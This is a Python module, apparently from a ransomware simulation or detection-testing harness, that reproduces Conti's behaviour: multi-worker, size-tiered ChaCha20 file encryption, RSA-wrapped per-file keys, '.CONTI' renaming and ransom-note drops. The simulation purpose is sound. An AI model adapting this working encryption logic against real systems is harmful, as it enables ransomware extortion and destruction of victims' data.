"""
conti_mutator.py provides a simplified FileMutator modelled on the leaked Conti ransomware.

Conti runs several worker threads that pull files from one queue and encrypt each in place with
a per-file random ChaCha key. Small files are fully encrypted, mid-sized files only at the
header, and large files only the first half. Each file's ChaCha key+nonce is wrapped with a
hardcoded RSA public key and appended to the file, the file is renamed with the ransomware's
extension, and a ransom note is dropped in every directory that held an encrypted file.
"""

import asyncio
import os
import random
from pathlib import Path

from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import padding, rsa
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms

from file_mutator import CHUNK, files_in, write_all
from simulation import FileMutator, Log
from syscall import SysCall

MIB = 1024 * 1024

RANSOM_NOTE_NAME = "R3ADM3.txt"
RANSOM_NOTE_BODY = "All of your files are encrypted.\nTo decrypt them, contact us.\n"


class ContiLikeEncryption(FileMutator):
    """
    Several worker pids drain one queue of files, encrypting each in place by size tier.

    Each file gets a fresh ChaCha key+nonce, wrapped under a hardcoded RSA public key and
    appended to the file, then renamed with `extension`. One ransom note is dropped per
    directory once the queue is drained.
    """

    def __init__(
        self,
        workers: int = 4,
        full_limit: int = 1 * MIB,
        header_limit: int = 5 * MIB,
        header_bytes: int = 64 * 1024,
        tail_ratio: float = 0.5,
        extension: str = ".CONTI",
        rsa_key_size: int = 4096,
    ) -> None:
        "Files <= full_limit are encrypted fully, <= header_limit only header_bytes, else tail_ratio"
        self.workers = workers
        self.full_limit = full_limit
        self.header_limit = header_limit
        self.header_bytes = header_bytes
        self.tail_ratio = tail_ratio
        self.extension = extension

        # Simulates the hardcoded, victim-specific RSA public key baked into the real binary
        self.__rsa_key = rsa.generate_private_key(public_exponent=65537, key_size=rsa_key_size)

    def encrypt_length(self, size: int) -> int:
        "Bytes at the start of a file of `size` bytes that get encrypted"
        if size <= self.full_limit:
            return size
        if size <= self.header_limit:
            return min(self.header_bytes, size)

        return int(size * self.tail_ratio)

    async def start(self, syscall: SysCall, safe_path: Path, log: Log) -> None:
        queue: asyncio.Queue[Path] = asyncio.Queue()
        dirs: set[Path] = set()
        for fp in files_in(safe_path):
            queue.put_nowait(fp)
            dirs.add(fp.parent)

        pids = random.sample(range(2, 2**22), self.workers)
        await asyncio.gather(*(self.__worker(syscall.as_pid(pid), queue, log) for pid in pids))

        for d in sorted(dirs):
            self.__drop_ransom_note(syscall, d, log)

    # Private

    async def __worker(self, syscall: SysCall, queue: asyncio.Queue[Path], log: Log) -> None:
        "Each worker owns one RSA-OAEP padding context, reused for every file it handles"
        oaep = self.__oaep_padding()

        while not queue.empty():
            fp = queue.get_nowait()
            n = self.encrypt_length(fp.stat().st_size)
            if n:
                self.__encrypt_head(syscall, fp, n, oaep)
            dst = self.__rename(syscall, fp)
            log(f"pid {syscall.pid} encrypted first {n} bytes of {fp} -> {dst}")
            await asyncio.sleep(0)

    def __encrypt_head(self, syscall: SysCall, fp: Path, n: int, oaep: padding.OAEP) -> None:
        """
        Reads the first n bytes of fp and writes them back encrypted under a fresh per-file
        ChaCha key+nonce, then appends that key+nonce wrapped under the RSA public key.
        """
        key, nonce = os.urandom(32), os.urandom(16)
        cipher = Cipher(algorithms.ChaCha20(key, nonce), mode=None)
        encryptor = cipher.encryptor()

        fd = syscall.open(fp, os.O_RDWR)
        try:
            head = b""
            while len(head) < n and (chunk := syscall.read(fd, min(CHUNK, n - len(head)))):
                head += chunk

            syscall.seek(fd, 0)
            write_all(syscall, fd, encryptor.update(head))

            wrapped = self.__rsa_key.public_key().encrypt(key + nonce, oaep)
            syscall.seek(fd, 0, os.SEEK_END)
            write_all(syscall, fd, wrapped)
        finally:
            syscall.close(fd)

    def __rename(self, syscall: SysCall, fp: Path) -> Path:
        dst = fp.with_name(fp.name + self.extension)
        syscall.rename(fp, dst)
        return dst

    def __drop_ransom_note(self, syscall: SysCall, directory: Path, log: Log) -> None:
        note = directory / RANSOM_NOTE_NAME
        fd = syscall.open(note, os.O_WRONLY | os.O_CREAT | os.O_TRUNC)
        try:
            write_all(syscall, fd, RANSOM_NOTE_BODY.encode())
        finally:
            syscall.close(fd)
        log(f"dropped ransom note {note}")

    @staticmethod
    def __oaep_padding() -> padding.OAEP:
        return padding.OAEP(
            mgf=padding.MGF1(algorithm=hashes.SHA256()),
            algorithm=hashes.SHA256(),
            label=None,
        )
